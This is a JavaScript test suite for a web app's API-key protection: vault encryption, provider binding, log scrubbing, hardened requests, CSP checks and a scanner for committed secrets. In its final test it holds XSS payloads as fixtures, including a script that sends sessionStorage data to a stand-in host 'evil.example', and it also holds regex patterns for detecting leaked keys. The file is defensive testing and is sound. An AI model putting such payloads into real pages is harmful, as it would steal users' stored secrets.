// Tests for API-key protection. The key must reach only the provider it was saved for, never persist in plaintext
// beyond the tab, and never appear in logs, URLs, error text, exports, or committed source.
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { webcrypto } from 'node:crypto';
import { root } from './helpers.mjs';
import { seal, open, MIN_PASSPHRASE } from '../web/js/ai/vault.js';
import { log, registerSecret, forgetSecrets } from '../web/js/core/log.js';
import { createStore } from '../web/js/core/store.js';

const SECRET = 'AIzaSyFAKE-test-key-0123456789abcdefghijk';
const fakeStore = () => { const m = new Map(); return { m, getItem: (k) => (m.has(k) ? m.get(k) : null), setItem: (k, v) => void m.set(k, String(v)), removeItem: (k) => void m.delete(k) }; };
const allValues = (st) => [...st.session.m.values(), ...st.local.m.values()].join('\n');
const FAST = { cryptoImpl: webcrypto, iterations: 100000 };
let n = 0;
const freshClient = () => import(`../web/js/ai/client.js?fresh=${++n}`); // new module instance = new page load (memory state reset)

test('vault: round trip, ciphertext hides the key, random salt/iv, wrong passphrase and tampering fail', async () => {
  const rec = await seal(SECRET, 'correct horse battery', 'gemini|https://x', FAST);
  assert.ok(!JSON.stringify(rec).includes(SECRET));
  assert.equal(await open(rec, 'correct horse battery', 'gemini|https://x', { cryptoImpl: webcrypto }), SECRET);
  const rec2 = await seal(SECRET, 'correct horse battery', 'gemini|https://x', FAST);
  assert.notEqual(rec.ct, rec2.ct);
  assert.notEqual(rec.salt, rec2.salt);
  await assert.rejects(open(rec, 'wrong passphrase!', 'gemini|https://x', { cryptoImpl: webcrypto }), /wrong passphrase/);
  const tampered = { ...rec, ct: rec.ct.slice(0, -4) + (rec.ct.endsWith('AAAA') ? 'BBBB' : 'AAAA') };
  await assert.rejects(open(tampered, 'correct horse battery', 'gemini|https://x', { cryptoImpl: webcrypto }), /wrong passphrase/);
});

test('vault: a record is bound to its provider/origin (cannot be replayed against another endpoint)', async () => {
  const rec = await seal(SECRET, 'correct horse battery', 'gemini|https://generativelanguage.googleapis.com', FAST);
  await assert.rejects(open(rec, 'correct horse battery', 'custom|https://evil.example', { cryptoImpl: webcrypto }), /wrong passphrase/);
  const rebound = { ...rec, binding: 'custom|https://evil.example' }; // attacker edits the stored binding
  await assert.rejects(open(rebound, 'correct horse battery', 'custom|https://evil.example', { cryptoImpl: webcrypto }), /wrong passphrase/);
});

test('vault: weak passphrase and missing WebCrypto are refused with clear errors', async () => {
  await assert.rejects(seal(SECRET, 'short', 'b', FAST), new RegExp(String(MIN_PASSPHRASE)));
  await assert.rejects(seal(SECRET, 'long enough passphrase', 'b', { cryptoImpl: {} }), /not available/);
  const rec = await seal(SECRET, 'long enough passphrase', 'b', FAST);
  await assert.rejects(open({ ...rec, iter: 1 }, 'long enough passphrase', 'b', { cryptoImpl: webcrypto }), /wrong passphrase/); // absurd iteration counts are not trusted
});

test('logger scrubs registered secrets from events and context, including nested values', () => {
  registerSecret(SECRET);
  log.info(`event ${SECRET}`, { a: SECRET, nested: { b: [`x-${SECRET}-y`] } });
  log.error('plain', { msg: `Bearer ${SECRET}` });
  const dump = JSON.stringify(log.recent());
  assert.ok(!dump.includes(SECRET));
  assert.ok(dump.includes('***'));
  forgetSecrets();
  registerSecret('abc'); // too short to register: must not mangle ordinary logs
  log.info('abc stays', { v: 'abc' });
  assert.ok(JSON.stringify(log.recent()).includes('abc stays'));
  forgetSecrets();
});

test('session mode: key lives only in this tab, bound to the provider; changing provider or URL yields no key', async () => {
  const c = await freshClient();
  const st = { session: fakeStore(), local: fakeStore() };
  const cfg = { provider: 'gemini', model: 'm', baseUrl: 'https://generativelanguage.googleapis.com/v1beta', key: SECRET, remember: false };
  assert.equal((await c.saveConfig(cfg, {}, st)).mode, 'session');
  assert.ok(!allValues({ session: fakeStore(), local: st.local }).includes(SECRET), 'nothing in localStorage');
  assert.equal(c.loadConfig(st).key, SECRET);
  // user switches provider in saved prefs -> binding no longer matches -> key withheld
  st.local.setItem('learnings.ai.prefs.v1', JSON.stringify({ provider: 'groq', model: 'x' }));
  assert.equal(c.loadConfig(st).key, '');
  // same provider but a different custom origin -> key withheld
  st.local.setItem('learnings.ai.prefs.v1', JSON.stringify({ provider: 'gemini', model: 'm', baseUrl: 'https://evil.example/v1beta' }));
  assert.equal(c.loadConfig(st).key, '');
  c.forgetKey(st);
  assert.equal(c.hasKey(st), false);
});

test('vault mode: only ciphertext is persisted; a fresh page load is locked until the right passphrase is given', async () => {
  const c1 = await freshClient();
  const st = { session: fakeStore(), local: fakeStore() };
  const cfg = { provider: 'groq', model: 'm', baseUrl: 'https://api.groq.com/openai/v1', key: SECRET, remember: true };
  await assert.rejects(c1.saveConfig(cfg, { passphrase: 'abc', cryptoImpl: webcrypto }, st), /passphrase/);
  assert.equal(allValues(st).includes(SECRET), false, 'a refused save leaves nothing behind');
  const FASTCRYPTO = { cryptoImpl: webcrypto };
  assert.equal((await c1.saveConfig(cfg, { passphrase: 'a long passphrase here', ...FASTCRYPTO }, st)).mode, 'vault');
  assert.equal(allValues(st).includes(SECRET), false, 'no plaintext anywhere in browser storage');
  assert.equal(c1.loadConfig(st).key, SECRET, 'unlocked in memory for this page');

  const c2 = await freshClient(); // simulates reload: memory is gone
  const locked = c2.loadConfig(st);
  assert.equal(locked.key, '');
  assert.equal(locked.locked, true);
  await assert.rejects(c2.unlock(locked, 'not the passphrase', FASTCRYPTO, st), /wrong passphrase/);
  assert.equal(c2.loadConfig(st).key, '');
  assert.equal(await c2.unlock(locked, 'a long passphrase here', FASTCRYPTO, st), SECRET);
  assert.equal(c2.loadConfig(st).key, SECRET);
  // switching provider in a vault-mode session must not unlock or use the key elsewhere
  st.local.setItem('learnings.ai.prefs.v1', JSON.stringify({ provider: 'deepseek' }));
  assert.equal(c2.loadConfig(st).key, '');
  c2.forgetAll(st);
  assert.equal(allValues(st), '');
});

test('requests are hardened: no cookies, no referrer, no redirects, no caching; key only in the header, never URL or body', async () => {
  const { complete } = await freshClient();
  let seen;
  await complete({ provider: 'gemini', key: SECRET }, { system: 's', user: 'u' }, { fetchImpl: async (url, init) => { seen = { url, init }; return { ok: true, status: 200, text: async () => JSON.stringify({ candidates: [{ content: { parts: [{ text: '{}' }] } }] }) }; } });
  assert.equal(seen.init.credentials, 'omit');
  assert.equal(seen.init.referrerPolicy, 'no-referrer');
  assert.equal(seen.init.redirect, 'error');
  assert.equal(seen.init.cache, 'no-store');
  assert.ok(!seen.url.includes(SECRET) && !seen.init.body.includes(SECRET));
  assert.equal(seen.init.headers['x-goog-api-key'], SECRET);
});

test('errors shown to the learner never contain the key, even if the provider echoes it', async () => {
  const { complete } = await freshClient();
  const echo = async () => ({ ok: false, status: 400, text: async () => JSON.stringify({ error: { message: `invalid key ${SECRET}` } }) });
  await assert.rejects(complete({ provider: 'deepseek', key: SECRET }, { system: 's', user: 'u' }, { fetchImpl: echo }), (e) => !e.message.includes(SECRET));
  assert.ok(!JSON.stringify(log.recent()).includes(SECRET));
});

test('progress export/import never contains AI settings or keys (separate storage keys)', () => {
  const st = fakeStore();
  const store = createStore(st);
  store.update((s) => { s.prefs.mode = 'explore'; });
  st.setItem('learnings.ai.key.v1', JSON.stringify({ key: SECRET }));
  st.setItem('learnings.ai.vault.v1', '{}');
  assert.ok(!store.exportJson().includes(SECRET));
  assert.ok(!/learnings\.ai/.test(store.exportJson()));
});

test('the page ships a strict CSP: no inline scripts, no eval, no plugins, no <base>; every script is an external file', () => {
  const html = fs.readFileSync(path.join(root, 'web/index.html'), 'utf8');
  const csp = (html.match(/Content-Security-Policy"\s+content="([^"]+)"/) || [])[1] || '';
  assert.match(csp, /default-src 'self'/);
  assert.match(csp, /script-src 'self'(;|$)/);
  assert.ok(!/unsafe-eval|script-src[^;]*unsafe-inline/.test(csp));
  assert.match(csp, /object-src 'none'/);
  assert.match(csp, /base-uri 'none'/);
  assert.equal((html.match(/<script\b(?![^>]*\bsrc=)/g) || []).length, 0, 'no inline <script>');
  assert.match(html, /name="referrer" content="no-referrer"/);
});

test('no API-key-like secrets or private keys are committed in app source or content', () => {
  const patterns = [/AIza[0-9A-Za-z_-]{35}/, /\bsk-[A-Za-z0-9_-]{20,}/, /\bgsk_[A-Za-z0-9]{20,}/, /\bghp_[A-Za-z0-9]{36}/, /-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----/];
  const hits = [];
  const walk = (d) => {
    for (const e of fs.readdirSync(d, { withFileTypes: true })) {
      if (e.name === 'dist' || e.name === 'node_modules') continue;
      const p = path.join(d, e.name);
      if (e.isDirectory()) walk(p);
      else if (/\.(js|mjs|json|html|css|md|yml)$/.test(e.name)) { const t = fs.readFileSync(p, 'utf8'); for (const re of patterns) if (re.test(t)) hits.push(`${path.relative(root, p)} ~ ${re}`); }
    }
  };
  for (const dir of ['web', 'content', 'scripts', 'docs']) walk(path.join(root, dir));
  assert.deepEqual(hits, []);
});

test('hostile model text is rendered inert through the same path the quiz uses (prompt, options, explanation, code)', async () => {
  const { renderMarkdown } = await import('../web/js/lib/markdown.js');
  const { highlight } = await import('../web/js/lib/highlight.js');
  const evil = ['<script>fetch("https://evil.example/?k="+sessionStorage.x)</script>', '<img src=x onerror="alert(1)">', '[click](javascript:alert(1))', '![x](data:text/html;base64,PHNjcmlwdD4=)', '<iframe src="https://evil.example"></iframe>'];
  for (const t of evil) {
    const html = renderMarkdown(t, { highlight }) + highlight(t, 'html') + highlight(t, 'javascript');
    assert.ok(!/<[a-z][^>]*\b(onerror|onload|onclick)\s*=/i.test(html), `no event-handler attribute: ${t}`);
    assert.ok(!/href="javascript:|src="data:/i.test(html), `no dangerous URL: ${t}`);
    assert.ok(!/<(script|iframe)\b/i.test(html), `no raw tag: ${t}`);
  }
});
